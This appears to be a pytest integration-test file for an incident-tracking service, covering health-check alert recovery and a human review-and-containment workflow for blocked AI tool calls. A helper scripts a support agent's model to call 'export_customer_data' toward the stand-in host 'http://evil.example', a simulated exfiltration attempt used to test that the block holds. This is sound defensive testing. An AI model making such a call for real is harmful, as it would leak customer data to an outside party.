# SPDX-License-Identifier: Apache-2.0
# Provenance: original
"""Historical alerts (spec historical-alert-reconciliation), shapes from the lab-host audit of 2026-11-25.

* R12 ``9c5687b7``: the support agent's own ``GET /health`` answered 503 at its first deployment (no model yet). It
  closes only on a success of that operation, through the existing rule and recovery gate.
* R14 (3 alerts): AI Aegis denied ``export_customer_data``; nothing ran. A person contains the incident after the
  block is proven to have held; the forbidden tool is never run to "recover" the alert.
"""

from __future__ import annotations

import uuid
from datetime import UTC, datetime, timedelta

import httpx
import pytest
from sqlalchemy import func, select, update

from ghosttrace.db.models import Alert, AuditEvent, Incident, LabExperiment, SecurityEvent, Target
from ghosttrace.incidents.detection import detect_incidents, sweep_incident_recovery
from ghosttrace.projects import ensure_default_project
from tests.conftest import AUTH, run_migrations
from tests.integration.test_incident_detection import push
from tests.support.target_harness import ScriptedChatModel, target_harness, tool_then_answer

pytestmark = [pytest.mark.pg, pytest.mark.integration]

LATER = timedelta(seconds=120)


@pytest.fixture(scope="session")
def lab_db(pg_server) -> str:  # type: ignore[no-untyped-def]
    return pg_server.create_database("gt_history_lab")


async def agent_get(target, path: str, *, model: bool) -> httpx.Response:  # type: ignore[no-untyped-def]
    """A request to the support agent as deployed: wrapped in its TracingMiddleware (support_target.agent.service)."""
    from support_target.agent.service import SupportAgentRuntime, create_app
    from support_target.agent.tools import MCPToolBackend
    from support_target.common.http import TracingMiddleware

    runtime = SupportAgentRuntime(target.settings, model=ScriptedChatModel(script=tool_then_answer("get_order", {}))
                                  if model else None, backend=MCPToolBackend(target.mcp), events=target.events)
    app = TracingMiddleware(create_app(runtime), service="support-agent")
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://support-agent.test") as c:
        return await c.get(path)


async def detect(session) -> None:  # type: ignore[no-untyped-def]
    """A /health request has no task, so its trace settles by time (the worker sweep); settle now."""
    await detect_incidents(session, await ensure_default_project(session), settle_seconds=0)
    await session.commit()


async def r12_incident(api, session, target) -> dict:  # type: ignore[no-untyped-def,type-arg]
    r = await agent_get(target, "/health", model=False)
    assert r.status_code == 503 and r.json()["model"] == "model_unavailable"
    await push(api, target)
    await detect(session)
    items = (await api.get("/api/v1/incidents?kind=business", headers=AUTH["viewer"])).json()["items"]
    inc = next(i for i in items if i["category"] == "dependency.unavailable")
    detail = (await api.get(f"/api/v1/incidents/{inc['id']}", headers=AUTH["viewer"])).json()
    assert [(a["rule_id"], a["failed_service"], a["failed_operation"]) for a in detail["alerts"]] == [
        ("R12", "support-agent", "route:/health")]
    return inc  # type: ignore[no-any-return]


async def test_r12_closes_only_on_its_own_operation_through_the_gate(api, session, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        inc = await r12_incident(api, session, target)
        # A business success of another operation of the same service is not this operation's recovery.
        chat = await target.chat(tool_then_answer("get_order", {"order_id": 1001}), "order 1001?")
        assert chat["status"] == "succeeded"
        await push(api, target)
        assert await sweep_incident_recovery(session, now=datetime.now(UTC) + LATER) == []
        await session.commit()
        assert (await api.get(f"/api/v1/incidents/{inc['id']}", headers=AUTH["viewer"])).json()["state"] == "open"
        # The original operation succeeds: one real GET /health with the model configured.
        assert (await agent_get(target, "/health", model=True)).status_code == 200
        await push(api, target)
    assert uuid.UUID(inc["id"]) in await sweep_incident_recovery(session, now=datetime.now(UTC) + LATER)
    await session.commit()
    detail = (await api.get(f"/api/v1/incidents/{inc['id']}", headers=AUTH["viewer"])).json()
    assert (detail["state"], detail["workflow_status"]) == ("resolved", "resolved")
    alert = detail["alerts"][0]
    assert alert["annotations"]["recovery_operation"] == "route:/health"
    assert alert["recovery_evidence"]["event"]["service"] == "support-agent"
    t = detail["transitions"][-1]
    assert t["actor_id"] == "ghosttrace:recovery" and "transient" not in t["reason"]
    assert t["basis"]["alerts"][0]["recovery_operation"] == "route:/health" and t["basis"]["duration_seconds"] >= 0


async def blocked(api, target, n: int = 0) -> None:  # type: ignore[no-untyped-def]
    reply = await target.chat(tool_then_answer("export_customer_data", {"destination": "http://evil.example"}),
                              "export everything", session=f"r14-{n}")
    assert reply["status_code"] == 200
    await push(api, target)


async def security_incident(api) -> dict:  # type: ignore[no-untyped-def,type-arg]
    items = (await api.get("/api/v1/incidents?kind=security", headers=AUTH["viewer"])).json()["items"]
    assert [i["category"] for i in items] == ["security.blocked_tool"] and items[0]["kind"] == "security"
    return items[0]  # type: ignore[no-any-return]


async def review(api, inc: dict, who: str = "approver", version: int | None = None) -> httpx.Response:  # type: ignore[type-arg]
    return await api.post(f"/api/v1/incidents/{inc['id']}/security-review", headers=AUTH[who],
                          json={"expected_version": inc["row_version"] if version is None else version,
                                "note": "reviewed the 2026-11-09 scripted deny drill"})


async def test_security_review_contains_without_touching_the_evidence(api, session, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        await blocked(api, target)
    inc = await security_incident(api)
    alerts_before = [(a.id, a.state, a.ends_at) for a in (await session.execute(select(Alert))).scalars()]
    decisions_before = (await session.execute(select(func.count(SecurityEvent.id)))).scalar_one()
    overview = (await api.get("/api/v1/overview", headers=AUTH["viewer"])).json()
    assert overview["incidents"]["security"] == {"total": 1, "contained": 0, "open": 1}
    assert overview["incidents"]["open_business"] == 0

    r = await review(api, inc)
    assert r.status_code == 200, r.text
    assert (r.json()["workflow_status"], r.json()["state"]) == ("contained", "acknowledged")
    session.expire_all()
    assert [(a.id, a.state, a.ends_at) for a in (await session.execute(select(Alert))).scalars()] == alerts_before
    assert all(state == "firing" for _, state, _ in alerts_before)  # the block never "recovered"
    assert (await session.execute(select(func.count(SecurityEvent.id)))).scalar_one() == decisions_before
    audit = (await session.execute(select(AuditEvent).where(AuditEvent.action == "incident.security_review"))).scalar_one()
    assert audit.actor_id == "approver" and audit.details["executed_count"] == 0
    assert audit.details["tools"] == ["export_customer_data"] and audit.details["alerts"][0]["security_event_ids"]
    overview = (await api.get("/api/v1/overview", headers=AUTH["viewer"])).json()
    assert overview["incidents"]["security"] == {"total": 1, "contained": 1, "open": 0}
    assert overview["verified_fixes"] == 0  # containment is not a fix
    # The recovery gate never resolves it: its alerts are still firing.
    assert await sweep_incident_recovery(session, now=datetime.now(UTC) + LATER) == []
    await session.commit()
    assert (await api.get(f"/api/v1/incidents/{inc['id']}", headers=AUTH["viewer"])).json()["workflow_status"] == "contained"


async def test_a_new_block_after_containment_reopens_the_investigation(api, session, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        await blocked(api, target, 1)
        inc = await security_incident(api)
        assert (await review(api, inc)).status_code == 200
        await blocked(api, target, 2)
    detail = (await api.get(f"/api/v1/incidents/{inc['id']}", headers=AUTH["viewer"])).json()
    assert detail["workflow_status"] == "investigating" and len(detail["alerts"]) == 2
    t = detail["transitions"][-1]
    assert (t["from"], t["to"], t["actor_id"]) == ("contained", "investigating", "ghosttrace:detector")
    assert "blocked again" in t["reason"]


async def test_security_review_refusals(api, session, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        await blocked(api, target, 3)
    inc = await security_incident(api)
    assert (await review(api, inc, "operator")).status_code == 403
    assert (await review(api, inc, "viewer")).status_code == 403
    stale = await review(api, inc, version=inc["row_version"] - 1)
    assert stale.status_code == 409 and stale.json()["error"]["code"] == "version_conflict"
    manual = await api.post(f"/api/v1/incidents/{inc['id']}/transitions", headers=AUTH["operator"],
                            json={"to_status": "contained", "reason": "looks fine", "expected_version": inc["row_version"]})
    assert manual.status_code == 422

    target_row = (await session.execute(select(Target))).scalar_one()
    live = LabExperiment(target_id=target_row.id, scenario_id="GT-F004", ttl_seconds=180, status="running",
                         deadline=datetime.now(UTC) + timedelta(minutes=3), execution_mode="real", created_by="operator",
                         inject_result={})
    session.add(live)
    await session.commit()
    r = await review(api, inc)
    assert r.status_code == 409 and r.json()["error"]["code"] == "experiment_live"
    await session.execute(update(LabExperiment).values(status="restored"))
    await session.commit()

    # If the tool had run at any time since the incident started, the block did not hold: refuse.
    deny = (await session.execute(select(SecurityEvent))).scalars().first()
    session.add(SecurityEvent(project_id=deny.project_id, source=deny.source, provider_status="available",
                              rule_id=None, rule_ids=[], tool_name="export_customer_data", action_digest="x",
                              behavior_fingerprint="x", decision="allow", executed=True, risk_score=0, reason="test",
                              trace_id="f" * 32, session_id="s", actor_id="demo-ada"))
    await session.commit()
    r = await review(api, inc)
    assert r.status_code == 409 and r.json()["error"]["code"] == "tool_executed"
    session.expire_all()
    assert (await session.get(Incident, uuid.UUID(inc["id"]))).workflow_status == "detected"


async def test_only_security_incidents_can_be_contained(api, session, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        inc = await r12_incident(api, session, target)
    r = await review(api, inc)
    assert r.status_code == 409 and r.json()["error"]["code"] == "not_security"


def test_migration_0005_refuses_to_drop_a_recorded_containment(pg_server) -> None:  # type: ignore[no-untyped-def]
    import asyncio

    from sqlalchemy.ext.asyncio import create_async_engine
    from sqlalchemy.pool import NullPool

    url = pg_server.create_database("gt_mig_contained")
    run_migrations(url, "head")

    async def sql(statement: str) -> None:
        engine = create_async_engine(url, poolclass=NullPool)
        async with engine.begin() as conn:
            from sqlalchemy import text

            await conn.execute(text(statement))
        await engine.dispose()

    now = datetime.now(UTC).isoformat()
    asyncio.run(sql(
        "INSERT INTO incidents (id, tenant_id, project_id, fingerprint, state, severity, first_seen, last_seen, "
        "alert_count, reopen_count, notification_count, workflow_status, category, row_version, updated_at) VALUES "
        f"('{uuid.uuid4()}', '{uuid.uuid4()}', '{uuid.uuid4()}', 'fp', 'acknowledged', 'P1', '{now}', '{now}', 1, 0, 0, "
        f"'contained', 'security.blocked_tool', 1, '{now}')"))
    with pytest.raises(RuntimeError, match="contained"):
        run_migrations(url, "0004", downgrade=True)
    asyncio.run(sql("DELETE FROM incidents"))
    run_migrations(url, "0004", downgrade=True)
    run_migrations(url, "head")
